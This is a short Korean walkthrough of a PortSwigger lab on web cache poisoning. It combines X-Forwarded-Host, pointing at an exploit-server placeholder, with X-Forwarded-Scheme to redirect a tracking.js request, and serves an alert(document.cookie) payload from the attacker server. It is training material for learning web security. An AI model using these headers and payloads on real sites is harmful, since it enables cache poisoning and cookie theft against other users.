# 여러 헤더를 이용한 웹 캐시 포이즈닝

- 원문: [Lab](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-with-multiple-headers)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

여러 헤더를 조합해 오염.

## 풀이

`X-Forwarded-Host`와 `X-Forwarded-Scheme`를 **함께** 써야 리다이렉트 Location이 공격자 호스트로 바뀐다.

1. `GET /resources/js/tracking.js`를 Repeater로 보낸다. `X-Forwarded-Host`만으로는 효과 없음.
2. `X-Forwarded-Scheme`를 HTTPS가 아닌 값으로 주면 302로 `https://` 같은 URL로 리다이렉트됨을 확인.
3. 둘을 함께 넣으면 302 Location이 공격자 호스트를 가리킨다:

```
X-Forwarded-Host: YOUR-EXPLOIT-SERVER-ID.exploit-server.net
X-Forwarded-Scheme: nothttps
```

4. 익스플로잇 서버 `/resources/js/tracking.js`에 `alert(document.cookie)` 저장 후, 위 헤더로 캐시를 오염시킨다.

## 포인트

- 두 헤더의 조합이 리다이렉트 대상을 결정 → `tracking.js` 요청을 공격자 서버로 캐시 오염.
